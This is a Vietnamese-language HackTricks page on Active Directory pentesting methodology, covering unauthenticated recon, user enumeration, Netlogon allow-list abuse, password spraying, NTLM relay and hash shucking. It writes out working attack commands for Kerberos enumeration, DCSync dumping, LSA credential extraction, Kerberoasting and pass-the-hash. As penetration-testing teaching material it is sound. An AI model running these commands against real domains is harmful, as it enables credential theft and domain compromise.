# <span class="translation-source-anchor" id="active-directory-methodology"></span>Phương pháp Active Directory

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-overview"></span>Tổng quan cơ bản

**Active Directory** là công nghệ nền tảng, giúp **quản trị viên mạng** tạo và quản lý hiệu quả **miền**, **người dùng** và **đối tượng** trong mạng. Công nghệ này được thiết kế để mở rộng quy mô, tạo điều kiện tổ chức số lượng lớn người dùng thành các **nhóm** và **nhóm con** dễ quản lý, đồng thời kiểm soát **quyền truy cập** ở nhiều cấp độ.

Cấu trúc của **Active Directory** gồm ba lớp chính: **miền**, **cây** và **rừng**. Một **miền** bao gồm tập hợp các đối tượng, chẳng hạn như **người dùng** hoặc **thiết bị**, dùng chung một cơ sở dữ liệu. **Cây** là các nhóm miền được liên kết với nhau bằng một cấu trúc chung, còn **rừng** là tập hợp nhiều cây, được liên kết với nhau thông qua **mối quan hệ tin cậy**, tạo thành lớp cao nhất trong cấu trúc tổ chức. Có thể chỉ định riêng **quyền truy cập** và **quyền giao tiếp** ở mỗi cấp độ này.

Các khái niệm chính trong **Active Directory** gồm:

1. **Thư mục** – Chứa mọi thông tin liên quan đến các đối tượng Active Directory.
2. **Đối tượng** – Chỉ các thực thể trong thư mục, bao gồm **người dùng**, **nhóm** hoặc **thư mục dùng chung**.
3. **Miền** – Là vùng chứa các đối tượng thư mục; nhiều miền có thể cùng tồn tại trong một **rừng**, mỗi miền duy trì tập hợp đối tượng riêng.
4. **Cây** – Nhóm các miền dùng chung một miền gốc.
5. **Rừng** – Cấp cao nhất trong cấu trúc tổ chức của Active Directory, gồm nhiều cây có **mối quan hệ tin cậy** với nhau.

**Dịch vụ miền Active Directory (AD DS)** bao gồm nhiều dịch vụ thiết yếu cho việc quản lý tập trung và giao tiếp trong mạng. Các dịch vụ này gồm:

1. **Dịch vụ miền** – Tập trung hóa việc lưu trữ dữ liệu và quản lý tương tác giữa **người dùng** với **miền**, bao gồm các chức năng **xác thực** và **tìm kiếm** .
2. **Dịch vụ chứng chỉ** – Quản lý việc tạo, phân phối và quản trị **chứng chỉ số** bảo mật.
3. **Dịch vụ thư mục nhẹ** – Hỗ trợ các ứng dụng tích hợp thư mục thông qua **giao thức LDAP**.
4. **Dịch vụ liên kết thư mục** – Cung cấp khả năng **đăng nhập một lần** , cho phép xác thực người dùng trên nhiều ứng dụng web trong cùng một phiên.
5. **Quản lý quyền** – Giúp bảo vệ tài liệu có bản quyền bằng cách kiểm soát việc phân phối và sử dụng trái phép.
6. **Dịch vụ DNS** – Thiết yếu để phân giải **tên miền**.

Để tìm hiểu giải thích chi tiết hơn, hãy xem: [**TechTerms - Định nghĩa Active Directory**](https://techterms.com/definition/active_directory)

### <span class="translation-source-anchor" id="kerberos-authentication"></span>**Xác thực Kerberos**

Để tìm hiểu cách **tấn công AD** , bạn cần **nắm rõ** quy trình **xác thực Kerberos**.\
[**Đọc trang này nếu bạn vẫn chưa biết cách hoạt động.**](kerberos-authentication.md)

## <span class="translation-source-anchor" id="cheat-sheet"></span>Bảng gian lận

Bạn có thể mang theo nhiều thứ đến [https://wadcoms.github.io/](https://wadcoms.github.io) để xem nhanh những lệnh có thể chạy nhằm liệt kê/khai thác AD.

> [!WARNING]
> Giao tiếp Kerberos thường **yêu cầu tên miền đầy đủ (FQDN)** để máy khách có thể lấy vé cho SPN chính xác. Truy cập máy bằng địa chỉ IP thường sẽ chuyển sang NTLM thay vì Kerberos.

## <span class="translation-source-anchor" id="recon-active-directory-no-credssessions"></span>Trinh sát Active Directory (không có thông tin xác thực/phiên)

Nếu bạn chỉ có quyền truy cập vào môi trường AD nhưng không có thông tin xác thực/phiên nào, bạn có thể:

- **Kiểm thử xâm nhập mạng:**
  - Quét mạng, tìm máy và cổng đang mở, rồi thử **khai thác lỗ hổng** hoặc **trích xuất thông tin xác thực** từ chúng (ví dụ: [máy in có thể là mục tiêu rất đáng chú ý](ad-information-in-printers.md)).
  - Liệt kê DNS có thể cung cấp thông tin về các máy chủ quan trọng trong miền, chẳng hạn như web, máy in, thư mục chia sẻ, VPN, phương tiện, v.v.
    - `gobuster dns -d domain.local -t 25 -w /opt/Seclist/Discovery/DNS/subdomain-top2000.txt`
  - Xem [**Phương pháp kiểm thử xâm nhập chung**](../../generic-methodologies-and-resources/pentesting-methodology.md) để biết thêm thông tin về cách thực hiện việc này.
- **Kiểm tra quyền truy cập null và Guest trên các dịch vụ SMB** (cách này không hoạt động trên các phiên bản Windows hiện đại):
  - `enum4linux -a -u "" -p "" <DC IP> && enum4linux -a -u "guest" -p "" <DC IP>`
  - `smbmap -u "" -p "" -P 445 -H <DC IP> && smbmap -u "guest" -p "" -P 445 -H <DC IP>`
  - `smbclient -U '%' -L //<DC IP> && smbclient -U 'guest%' -L //`
  - Bạn có thể tìm hướng dẫn chi tiết hơn về cách liệt kê máy chủ SMB tại đây:


{{#ref}}
../../network-services-pentesting/pentesting-smb/
{{#endref}}

- **Liệt kê LDAP**
  - `nmap -n -sV --script "ldap* and not brute" -p 389 <DC IP>`
  - Bạn có thể tìm hướng dẫn chi tiết hơn về cách liệt kê LDAP tại đây (hãy **đặc biệt chú ý đến quyền truy cập ẩn danh**):


{{#ref}}
../../network-services-pentesting/pentesting-ldap.md
{{#endref}}

- **Đầu độc mạng**
  - Thu thập thông tin xác thực bằng cách [**mạo danh các dịch vụ với Responder**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md)
  - Truy cập máy chủ bằng cách [**lợi dụng tấn công chuyển tiếp**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack)
  - Thu thập thông tin xác thực bằng cách **phơi bày** [**các dịch vụ UPnP giả với evil-S**](../../network-services-pentesting/1900-udp-ssdp-upnp-spoofing.md)[**SDP**](https://medium.com/@nickvangilder/exploiting-multifunction-printers-during-a-penetration-test-engagement-28d3840d8856)
- [**OSINT**](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/external-recon-methodology/index.html):
  - Trích xuất tên người dùng/tên đầy đủ từ tài liệu nội bộ, mạng xã hội, các dịch vụ (chủ yếu là web) trong môi trường miền, cũng như từ các nguồn công khai.
  - Nếu tìm được tên đầy đủ của nhân viên công ty, bạn có thể thử các **quy ước đặt tên người dùng AD (**[**đọc nội dung này**](https://activedirectorypro.com/active-directory-user-naming-convention/)). Các quy ước phổ biến nhất là: _NameSurname_, _Name.Surname_, _NamSur_ (3 chữ cái mỗi tên), _Nam.Sur_, _NSurname_, _N.Surname_, _SurnameName_, _Surname.Name_, _SurnameN_, _Surname.N_, 3 _chữ cái ngẫu nhiên và 3 chữ số ngẫu nhiên_ (abc123).
  - Tools:
    - [w0Tx/generate-ad-username](https://github.com/w0Tx/generate-ad-username)
    - [urbanadventurer/username-anarchy](https://github.com/urbanadventurer/username-anarchy)

### <span class="translation-source-anchor" id="user-enumeration"></span>Liệt kê người dùng

- **Liệt kê SMB/LDAP ẩn danh:** Xem các trang [**kiểm thử xâm nhập SMB**](../../network-services-pentesting/pentesting-smb/index.html) và [**kiểm thử xâm nhập LDAP**](../../network-services-pentesting/pentesting-ldap.md).
- **Liệt kê bằng Kerbrute**: Khi có **yêu cầu tên người dùng không hợp lệ** , máy chủ sẽ phản hồi bằng mã **lỗi Kerberos** _KRB5KDC_ERR_C_PRINCIPAL_UNKNOWN_, cho phép chúng ta xác định tên người dùng không hợp lệ. **Tên người dùng hợp lệ** sẽ trả về **TGT trong phản hồi AS-REP** hoặc lỗi _KRB5KDC_ERR_PREAUTH_REQUIRED_, cho biết người dùng cần thực hiện xác thực trước.
- **Không cần xác thực qua MS-NRPC**: Sử dụng auth-level = 1 (Không xác thực) trên giao diện MS-NRPC (Netlogon) của bộ điều khiển miền. Phương thức này gọi hàm `DsrGetDcNameEx2` sau khi liên kết với giao diện MS-NRPC để kiểm tra xem người dùng hoặc máy tính có tồn tại hay không mà không cần thông tin xác thực. Công cụ [NauthNRPC](https://github.com/sud0Ru/NauthNRPC) triển khai kiểu liệt kê này. Bạn có thể tìm thấy nghiên cứu [tại đây](https://media.kasperskycontenthub.com/wp-content/uploads/sites/43/2024/05/22190247/A-journey-into-forgotten-Null-Session-and-MS-RPC-interfaces.pdf)<sup>[[11]](#references)</sup>

```bash
./kerbrute_linux_amd64 userenum -d lab.ropnop.com --dc 10.10.10.10 usernames.txt #From https://github.com/ropnop/kerbrute/releases

nmap -p 88 --script=krb5-enum-users --script-args="krb5-enum-users.realm='DOMAIN'" <IP>
Nmap -p 88 --script=krb5-enum-users --script-args krb5-enum-users.realm='<domain>',userdb=/root/Desktop/usernames.txt <IP>

msf> use auxiliary/gather/kerberos_enumusers

crackmapexec smb dominio.es  -u '' -p '' --users | awk '{print $4}' | uniq
python3 nauth.py -t target -u users_file.txt #From https://github.com/sud0Ru/NauthNRPC
```

- **Máy chủ OWA (Outlook Web Access)**

Nếu tìm thấy một trong những máy chủ này trong mạng, bạn cũng có thể **liệt kê người dùng trên đó**. Ví dụ, bạn có thể dùng công cụ [**MailSniper**](https://github.com/dafthack/MailSniper):

```bash
ipmo C:\Tools\MailSniper\MailSniper.ps1
# Get info about the domain
Invoke-DomainHarvestOWA -ExchHostname [ip]
# Enumerate valid users from a list of potential usernames
Invoke-UsernameHarvestOWA -ExchHostname [ip] -Domain [domain] -UserList .\possible-usernames.txt -OutFile valid.txt
# Password spraying
Invoke-PasswordSprayOWA -ExchHostname [ip] -UserList .\valid.txt -Password Summer2021
# Get addresses list from the compromised mail
Get-GlobalAddressList -ExchHostname [ip] -UserName [domain]\[username] -Password Summer2021 -OutFile gal.txt
```

> [!WARNING]
> Bạn có thể tìm danh sách tên người dùng trong [**kho lưu trữ GitHub này**](https://github.com/danielmiessler/SecLists/tree/master/Usernames/Names) và kho lưu trữ này ([**statistically-likely-usernames**](https://github.com/insidetrust/statistically-likely-usernames)).
>
> Tuy nhiên, từ bước trinh sát trước đó, bạn nên có **tên những người làm việc tại công ty** . Với tên và họ, bạn có thể dùng tập lệnh [**namemash.py**](https://gist.github.com/superkojiman/11076951) để tạo các tên người dùng có khả năng hợp lệ.

### <span class="translation-source-anchor" id="netlogon-vulnerable-channel-allow-list-abuse-onelogon"></span>Lạm dụng danh sách cho phép kênh dễ bị tấn công Netlogon (Onelogon)

Ngay cả khi **Zerologon** đã được vá trên DC, các tài khoản được đưa rõ ràng vào danh sách cho phép vẫn có thể bị khai thác thông qua **hành vi kênh bảo mật Netlogon cũ/dễ bị tấn công**. Cấu hình rủi ro nằm trong GPO **`Domain controller: Allow vulnerable Netlogon secure channel connections`** hoặc giá trị registry tương ứng **`HKLM\SYSTEM\CurrentControlSet\Services\Netlogon\Parameters\VulnerableChannelAllowList`**.

Giá trị đó là một **bộ mô tả bảo mật SDDL** (xem [Bộ mô tả bảo mật](security-descriptors.md)). Bất kỳ tài khoản hoặc nhóm nào được cấp ACE liên quan trong DACL đều có thể bị nhắm mục tiêu. Ví dụ, `O:BAG:BAD:(A;;RC;;;WD)` thực chất đưa **Tất cả mọi người** vào danh sách cho phép.

Quy trình thao tác thực tế:

1. **Xác định các principal được cho phép** bằng cách kiểm tra cả **SYSVOL/GPO** lẫn **registry trực tiếp trên DC**.
2. **Phân giải SID** tìm thấy trong SDDL thành người dùng/máy tính AD thực tế, ưu tiên **tài khoản máy DC**, **tài khoản tin cậy** và các máy có đặc quyền khác.
3. Liên tục thử **xác thực MS-NRPC / Netlogon** bằng tài khoản được cho phép.
4. Sau khi đoán đúng, lạm dụng **chức năng đặt mật khẩu Netlogon** để đặt lại mật khẩu tài khoản mục tiêu (PoC công khai đặt mật khẩu thành chuỗi rỗng).<sup>[[9]](#references)[[10]](#references)</sup>

Ví dụ phân loại nhanh / môi trường thử nghiệm từ hiện vật công khai:

```bash
# Enumerate allow-listed accounts (scanner requires privileged registry access on the DC)
poetry run scan --dc-ip <DC_IP> --username <USER> --password <PASSWORD>

# Meet-in-the-middle attack against an allow-listed account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>'

# Faster 24-bit brute force when you control another computer account
poetry run onelogon --dc-ip <DC_IP> --dc-name <DC_HOSTNAME> --username '<TARGET_ACCOUNT>' \
  --comp-username '<COMP_ACCOUNT>' --comp-pass '<COMP_PASSWORD>'
```

Notes:

- **Công cụ quét** hữu ích vì danh sách cho phép có hiệu lực có thể nằm trong **SYSVOL**, trong **registry** hoặc ở cả hai nơi.
- Bản thân đường khai thác này rất quan trọng vì nó **không yêu cầu đặc quyền Quản trị viên miền** sau khi xác định được tài khoản dễ bị tấn công.
- Chiếm được **tài khoản máy của Bộ điều khiển miền** , chẳng hạn như `DC$`, đặc biệt nguy hiểm vì việc đặt lại mật khẩu đó có thể trực tiếp mở ra các đường dẫn rộng hơn để **chiếm quyền AD** .
- **Khả năng brute-force** tùy thuộc vào chế độ: hiện vật công khai mô tả cách tiếp cận meet-in-the-middle, brute-force **24 bit** khi có sẵn một tài khoản máy tính khác và các biến thể **32 bit** chậm hơn.

Lưu ý về phát hiện / tăng cường bảo mật:

- Kiểm tra chính sách danh sách cho phép và xóa mọi thứ, ngoại trừ các trường hợp ngoại lệ tương thích tạm thời được yêu cầu rõ ràng.
- Theo dõi các sự kiện **System** trên DC **5827/5828/5829/5830/5831** để phát hiện các kết nối Netlogon dễ bị tấn công bị từ chối, được phát hiện hoặc được chính sách cho phép rõ ràng.
- Coi các tài khoản trong `VulnerableChannelAllowList` là **rủi ro cao** cho đến khi loại bỏ được sự phụ thuộc vào hệ thống cũ.

### <span class="translation-source-anchor" id="knowing-one-or-several-usernames"></span>Biết một hoặc một vài tên người dùng

Được rồi, vậy là bạn đã biết một tên người dùng hợp lệ nhưng không có mật khẩu... Vậy hãy thử:

- [**ASREPRoast**](asreproast.md): Nếu người dùng **không có** thuộc tính _DONT_REQ_PREAUTH_ , bạn có thể **yêu cầu một thông điệp AS_REP** cho người dùng đó; thông điệp sẽ chứa dữ liệu được mã hóa bằng một khóa dẫn xuất từ mật khẩu của họ.
- [**Password Spraying**](password-spraying.md): Hãy thử các **mật khẩu phổ biến nhất** với từng người dùng đã phát hiện; có thể ai đó đang dùng mật khẩu yếu (hãy nhớ đến chính sách mật khẩu!).
  - Lưu ý rằng bạn cũng có thể **thử password spraying trên máy chủ OWA** để tìm cách truy cập máy chủ thư của người dùng.


{{#ref}}
password-spraying.md
{{#endref}}

### <span class="translation-source-anchor" id="llmnrnbt-ns-poisoning"></span>Đầu độc LLMNR/NBT-NS

Bạn có thể **thu thập** một số **hash** thử thách để bẻ khóa bằng cách **đầu độc** một số giao thức trên **mạng**:


{{#ref}}
../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md
{{#endref}}

### <span class="translation-source-anchor" id="ntlm-relay"></span>Chuyển tiếp NTLM

Việc liệt kê Active Directory cung cấp tên người dùng, địa chỉ email và quy luật đặt tên, các máy chủ tiềm năng cùng những dịch vụ có thể bị ép xác thực. Dùng thông tin đó để xác định các [**cuộc tấn công chuyển tiếp**](../../generic-methodologies-and-resources/pentesting-network/spoofing-llmnr-nbt-ns-mdns-dns-and-wpad-and-relay-attacks.md#relay-attack) NTLM khả thi và những đường xâm nhập tiềm năng vào môi trường AD.

### <span class="translation-source-anchor" id="netexec-workspace-driven-recon--relay-posture-checks"></span>Thăm dò và kiểm tra trạng thái chuyển tiếp dựa trên workspace của NetExec

- Dùng **workspace `nxcdb`** để lưu trạng thái thăm dò AD riêng cho từng lần kiểm tra: `workspace create <name>` tạo cơ sở dữ liệu SQLite riêng cho từng giao thức trong `~/.nxc/workspaces/<name>` (smb/mssql/winrm/ldap, v.v.). Chuyển chế độ xem bằng `proto smb|mssql|winrm` và liệt kê thông tin xác thực đã thu thập bằng `creds`. Xóa thủ công dữ liệu nhạy cảm khi hoàn tất: `rm -rf ~/.nxc/workspaces/<name>`.<sup>[[6]](#references)</sup>
- Khám phá nhanh mạng con bằng **`netexec smb <cidr>`** sẽ hiển thị **miền**, **bản dựng hệ điều hành**, **yêu cầu ký SMB** và **xác thực rỗng**. Các máy hiển thị `(signing:False)` **dễ bị tấn công chuyển tiếp**, trong khi DC thường yêu cầu ký.
- Tạo **tên máy chủ trong /etc/hosts** trực tiếp từ đầu ra của NetExec để dễ nhắm mục tiêu:

```bash
netexec smb 10.2.10.0/24 --generate-hosts-file hosts
cat hosts /etc/hosts | sponge /etc/hosts
```

- Khi **chuyển tiếp SMB tới DC bị chặn** do bật ký, hãy kiểm tra trạng thái **LDAP** : `netexec ldap <dc>` làm nổi bật `(signing:None)` / liên kết kênh yếu. Một DC yêu cầu ký SMB nhưng tắt ký LDAP vẫn là mục tiêu khả thi để **chuyển tiếp sang LDAP** , nhằm khai thác như **RBCD không cần SPN**.

### <span class="translation-source-anchor" id="client-side-printer-credential-leaks--bulk-domain-credential-validation"></span>Rò rỉ thông tin xác thực máy in phía máy khách → xác thực hàng loạt thông tin xác thực miền

- Giao diện web/máy in đôi khi **nhúng mật khẩu quản trị đã bị che trong HTML**. Xem mã nguồn/công cụ dành cho nhà phát triển có thể làm lộ mật khẩu dạng văn bản thuần (ví dụ: `<input value="<password>">`), cho phép truy cập bằng xác thực Basic vào kho quét/in.
- Các lệnh in đã truy xuất có thể chứa **tài liệu hướng dẫn nhân viên mới dạng văn bản thuần** cùng mật khẩu riêng của từng người dùng. Hãy giữ đúng các cặp khi kiểm tra:<sup>[[6]](#references)</sup>

```bash
cat IT_Procedures.txt | grep Username: | cut -d' ' -f2 > usernames
cat IT_Procedures.txt | grep Password: | cut -d' ' -f3 > passwords
netexec smb <dc> -u usernames -p passwords --no-bruteforce --continue-on-success
```

### <span class="translation-source-anchor" id="steal-ntlm-creds"></span>Đánh cắp thông tin xác thực NTLM

Nếu bạn có thể **truy cập các PC hoặc thư mục chia sẻ khác** bằng **người dùng null hoặc guest** , bạn có thể **đặt các tệp** (chẳng hạn tệp SCF); nếu bằng cách nào đó có người truy cập, chúng sẽ k**ích hoạt xác thực NTLM tới bạn** để bạn có thể **đánh cắp** **thử thách NTLM** để bẻ khóa:


{{#ref}}
../ntlm/places-to-steal-ntlm-creds.md
{{#endref}}

### <span class="translation-source-anchor" id="hash-shucking--nt-candidate-attacks"></span>Hash Shucking & Tấn công NT-Candidate

**Hash shucking** xem mọi hash NT bạn đã có là mật khẩu ứng viên cho các định dạng khác chậm hơn, có vật liệu khóa được suy ra trực tiếp từ hash NT. Thay vì vét cạn các cụm mật khẩu dài trong vé Kerberos RC4, thử thách NetNTLM hoặc thông tin xác thực được lưu trong bộ nhớ đệm, bạn đưa các hash NT vào các chế độ NT-candidate của Hashcat để kiểm tra việc dùng lại mật khẩu mà không cần biết mật khẩu dạng văn bản thuần. Cách này đặc biệt hiệu quả sau khi xâm nhập miền, khi bạn có thể thu thập hàng nghìn hash NT hiện tại và trong quá khứ.<sup>[[5]](#references)</sup>

Dùng shucking khi:

- Bạn có một tập hợp NT lấy từ DCSync, bản kết xuất SAM/SECURITY hoặc kho thông tin xác thực và cần kiểm tra việc dùng lại mật khẩu ở các miền/rừng khác.
- Bạn thu được dữ liệu Kerberos dựa trên RC4 (`$krb5tgs$23$`, `$krb5asrep$23$`), phản hồi NetNTLM hoặc dữ liệu DCC/DCC2.
- Bạn muốn nhanh chóng chứng minh việc dùng lại mật khẩu cho các cụm mật khẩu dài, không thể bẻ khóa, rồi lập tức chuyển hướng bằng Pass-the-Hash.

Kỹ thuật này **không hoạt động** với các loại mã hóa có khóa không phải hash NT (ví dụ: Kerberos etype 17/18 AES). Nếu miền chỉ áp dụng AES, bạn phải quay lại các chế độ mật khẩu thông thường.

#### <span class="translation-source-anchor" id="building-an-nt-hash-corpus"></span>Xây dựng tập hợp hash NT

- **DCSync/NTDS** – Dùng `secretsdump.py` cùng lịch sử để lấy tập hash NT lớn nhất có thể (và các giá trị trước đó):

  ```bash
  secretsdump.py <domain>/<user>@<dc_ip> -just-dc-ntlm -history -user-status -outputfile smoke_dump
  grep -i ':::' smoke_dump.ntds | awk -F: '{print $4}' | sort -u > nt_candidates.txt
  ```

  Các mục lịch sử mở rộng đáng kể tập ứng viên vì Microsoft có thể lưu trữ tới 24 hash trước đó cho mỗi tài khoản. Để biết thêm cách thu thập bí mật NTDS, xem:

{{#ref}}
dcsync.md
{{#endref}}

- **Kết xuất bộ nhớ đệm trên thiết bị đầu cuối** – `nxc smb <ip> -u <local_admin> -p <password> --local-auth --lsa` (hoặc Mimikatz `lsadump::sam /patch`) trích xuất dữ liệu SAM/SECURITY cục bộ và thông tin đăng nhập miền được lưu trong bộ nhớ đệm (DCC/DCC2). Loại bỏ trùng lặp rồi thêm các hash đó vào cùng danh sách `nt_candidates.txt`.
- **Theo dõi siêu dữ liệu** – Giữ lại tên người dùng/miền tương ứng với mỗi hash (ngay cả khi danh sách từ chỉ chứa giá trị hex). Các hash trùng khớp cho biết ngay principal nào đang dùng lại mật khẩu khi Hashcat in ra ứng viên khớp.
- Ưu tiên các ứng viên từ cùng một rừng hoặc một rừng đáng tin cậy; điều này tối đa hóa khả năng trùng khớp khi shucking.

#### <span class="translation-source-anchor" id="hashcat-nt-candidate-modes"></span>Các chế độ NT-candidate của Hashcat

| Loại hash                                | Chế độ mật khẩu | Chế độ NT-candidate |
| ---------------------------------------- | ------------- | ----------------- |
| Thông tin xác thực miền được lưu đệm (DCC)          | 1100          | 31500             |
| Thông tin xác thực miền được lưu đệm 2 (DCC2)       | 2100          | 31600             |
| NetNTLMv1 / NetNTLMv1+ESS                | 5500          | 27000             |
| NetNTLMv2                                | 5600          | 27100             |
| Kerberos 5 etype 23 AS-REQ – Xác thực trước      | 7500          | _N/A_             |
| TGS-REP của Kerberos 5 etype 23 (Kerberoast) | 13100         | 35300             |
| AS-REP Kerberos 5, loại mã hóa 23               | 18200         | 35400             |

Notes:

- Đầu vào NT-candidate **phải luôn là các NT hash thô gồm 32 ký tự hex**. Tắt các bộ quy tắc (không dùng `-r`, không dùng chế độ kết hợp), vì việc biến đổi sẽ làm hỏng dữ liệu khóa của candidate.
- Các chế độ này vốn không nhanh hơn, nhưng không gian khóa NTLM (~30.000 MH/s trên M3 Max) nhanh hơn khoảng 100 lần so với Kerberos RC4 (~300 MH/s). Thử một danh sách NT được tuyển chọn tiết kiệm hơn nhiều so với việc dò toàn bộ không gian mật khẩu ở định dạng chậm.
- Luôn chạy **bản dựng Hashcat mới nhất** (`git clone https://github.com/hashcat/hashcat && make install`) vì các chế độ 31500/31600/35300/35400 mới được phát hành gần đây.<sup>[[7]](#references)</sup>
- Hiện chưa có chế độ NT cho AS-REQ Pre-Auth, còn các etype AES (19600/19700) yêu cầu mật khẩu dạng rõ vì khóa của chúng được tạo bằng PBKDF2 từ mật khẩu UTF-16LE, chứ không phải từ NT hash thô.

#### <span class="translation-source-anchor" id="example--kerberoast-rc4-mode-35300"></span>Ví dụ – Kerberoast RC4 (chế độ 35300)

1. Thu thập TGS RC4 cho một SPN mục tiêu bằng tài khoản người dùng có ít đặc quyền (xem trang Kerberoast để biết chi tiết):

{{#ref}}
kerberoast.md
{{#endref}}

   ```bash
   GetUserSPNs.py -dc-ip <dc_ip> -request <domain>/<user> -outputfile roastable_TGS
   ```

2. Dùng danh sách NT để xử lý vé:

   ```bash
   hashcat -m 35300 roastable_TGS nt_candidates.txt
   ```

   Hashcat tạo khóa RC4 từ từng NT candidate và xác thực blob `$krb5tgs$23$...`. Kết quả khớp xác nhận tài khoản dịch vụ sử dụng một trong các NT hash hiện có của bạn.

3. Ngay lập tức chuyển sang PtH:

   ```bash
   nxc smb <dc_ip> -u roastable -H <matched_nt_hash>
   ```

   Nếu cần, bạn có thể khôi phục mật khẩu dạng rõ sau bằng `hashcat -m 1000 <matched_hash> wordlists/`.

#### <span class="translation-source-anchor" id="example--cached-credentials-mode-31600"></span>Ví dụ – Thông tin xác thực được lưu đệm (chế độ 31600)

1. Trích xuất thông tin đăng nhập được lưu đệm từ một máy trạm đã bị xâm nhập:

   ```bash
   nxc smb <host_ip> -u localadmin -p '<password>' --local-auth --lsa > lsa_dump.txt
   ```

2. Sao chép dòng DCC2 của người dùng miền đáng chú ý vào `dcc2_highpriv.txt` rồi xử lý:

   ```bash
   hashcat -m 31600 dcc2_highpriv.txt nt_candidates.txt
   ```

3. Một kết quả khớp thành công sẽ cho ra NT hash vốn đã có trong danh sách của bạn, chứng minh rằng người dùng có thông tin xác thực được lưu trong bộ nhớ đệm đang dùng lại mật khẩu. Hãy dùng trực tiếp để PtH (`nxc smb <dc_ip> -u highpriv -H <hash>`) hoặc brute-force ở chế độ NTLM nhanh để khôi phục chuỗi.

Quy trình tương tự áp dụng cho phản hồi thử thách NetNTLM (`-m 27000/27100`) và DCC (`-m 31500`). Khi xác định được kết quả khớp, bạn có thể khởi chạy relay, PtH qua SMB/WMI/WinRM hoặc bẻ lại NT hash ngoại tuyến bằng mask/rule.



## <span class="translation-source-anchor" id="enumerating-active-directory-with-credentialssession"></span>Liệt kê Active Directory CÓ thông tin xác thực/phiên

Ở giai đoạn này, bạn cần **đã xâm phạm được thông tin xác thực hoặc một phiên của tài khoản miền hợp lệ.** Nếu có thông tin xác thực hợp lệ hoặc một shell với tư cách người dùng miền, **hãy nhớ rằng các phương án đã nêu trước đó vẫn có thể dùng để xâm phạm những người dùng khác**.

Trước khi bắt đầu liệt kê đã xác thực, hãy tìm hiểu **vấn đề double-hop của Kerberos**.


{{#ref}}
kerberos-double-hop-problem.md
{{#endref}}

### <span class="translation-source-anchor" id="enumeration"></span>Liệt kê

Xâm phạm được một tài khoản là **bước tiến lớn trong việc đánh giá miền**, vì điều đó cho phép **liệt kê Active Directory** đã xác thực:

Về [**ASREPRoast**](asreproast.md), giờ đây bạn có thể tìm thấy mọi người dùng có khả năng dễ bị tấn công, còn với [**Password Spraying**](password-spraying.md), bạn có thể lấy **danh sách tất cả tên người dùng** rồi thử mật khẩu của tài khoản đã bị xâm phạm, mật khẩu trống và các mật khẩu mới có triển vọng.

- Bạn có thể dùng [**CMD để thực hiện trinh sát cơ bản**](../basic-cmd-for-pentesters.md#domain-info)
- Bạn cũng có thể dùng [**PowerShell để trinh sát**](../basic-powershell-for-pentesters/index.html), cách này kín đáo hơn
- Bạn cũng có thể [**dùng powerview**](../basic-powershell-for-pentesters/powerview.md) để trích xuất thông tin chi tiết hơn
- Một công cụ tuyệt vời khác để trinh sát Active Directory là [**BloodHound**](bloodhound.md). Công cụ này **không kín đáo lắm** (tùy vào phương thức thu thập bạn sử dụng), nhưng **nếu bạn không bận tâm** thì nhất định nên thử. Tìm xem người dùng nào có thể RDP, tìm đường dẫn đến các nhóm khác, v.v.
  - **Các công cụ tự động khác để liệt kê AD gồm:** [**AD Explorer**](bloodhound.md#ad-explorer), [**ADRecon**](bloodhound.md#adrecon), [**Group3r**](bloodhound.md#group3r), [**PingCastle**](bloodhound.md#pingcastle).
- [**bản ghi DNS của AD**](ad-dns-records.md), vì chúng có thể chứa thông tin hữu ích.
- Một **công cụ có giao diện đồ họa** mà bạn có thể dùng để liệt kê thư mục là **AdExplorer.exe** thuộc bộ **SysInternal** .
- Bạn cũng có thể tìm kiếm trong cơ sở dữ liệu LDAP bằng **ldapsearch** để tìm thông tin xác thực trong các trường _userPassword_ & _unixUserPassword_, hoặc thậm chí trong ghi chú _description_ và _info_ của người dùng. Một chuỗi trông giống mật khẩu nhưng không có nhãn trong _info_ chỉ là ứng viên: hãy xác minh riêng mục đích và tính hợp lệ của nó, đồng thời không đưa nội dung ghi chú vào kết quả liệt kê thường lệ. Xem [Mật khẩu trong bình luận của người dùng AD trên PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Active%20Directory%20Attack.md#password-in-ad-user-comment) để biết các phương pháp khác.
- Khi được cấp quyền, hãy xem lại các tập lệnh đăng nhập miền và ánh xạ ổ đĩa **có thể truy cập** trong `\\<dc>\NETLOGON` hoặc `\\<dc>\SYSVOL\<domain>\scripts`. [Microsoft ghi lại](https://learn.microsoft.com/en-us/troubleshoot/windows-server/active-directory/netlogon-share-not-present-after-install-ad-ds-on-full-read-only-domain-controller) vai trò thư mục tập lệnh của vùng chia sẻ NETLOGON. Trước tiên, hãy liệt kê tên, sau đó chỉ kiểm tra những tập lệnh liên quan mà bạn có thể đọc, trong giới hạn kích thước; không đổ toàn bộ nội dung vùng chia sẻ hoặc in giá trị thông tin xác thực trong quá trình liệt kê thường lệ. Lệnh gọi PowerShell đến [`ConvertTo-SecureString -AsPlainText`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.security/convertto-securestring) **không** bảo vệ mật khẩu dạng chữ thường được lưu trong tập lệnh. Chỉ riêng lệnh gọi này không chứng minh rằng bí mật được mã hóa cứng: hãy truy vết đầu vào thực tế, rồi kiểm tra riêng tài khoản, tính hợp lệ của thông tin xác thực và các đặc quyền. Tập lệnh miền là bước rà soát chia sẻ từ xa, tách biệt với việc liệt kê máy chủ cục bộ.
- Nếu đang dùng **Linux**, bạn cũng có thể liệt kê miền bằng [**pywerview**](https://github.com/the-useless-one/pywerview).
- Bạn cũng có thể thử các công cụ tự động như:
  - [**tomcarver16/ADSearch**](https://github.com/tomcarver16/ADSearch)
  - [**61106960/adPEAS**](https://github.com/61106960/adPEAS)
- **Trích xuất toàn bộ người dùng miền**

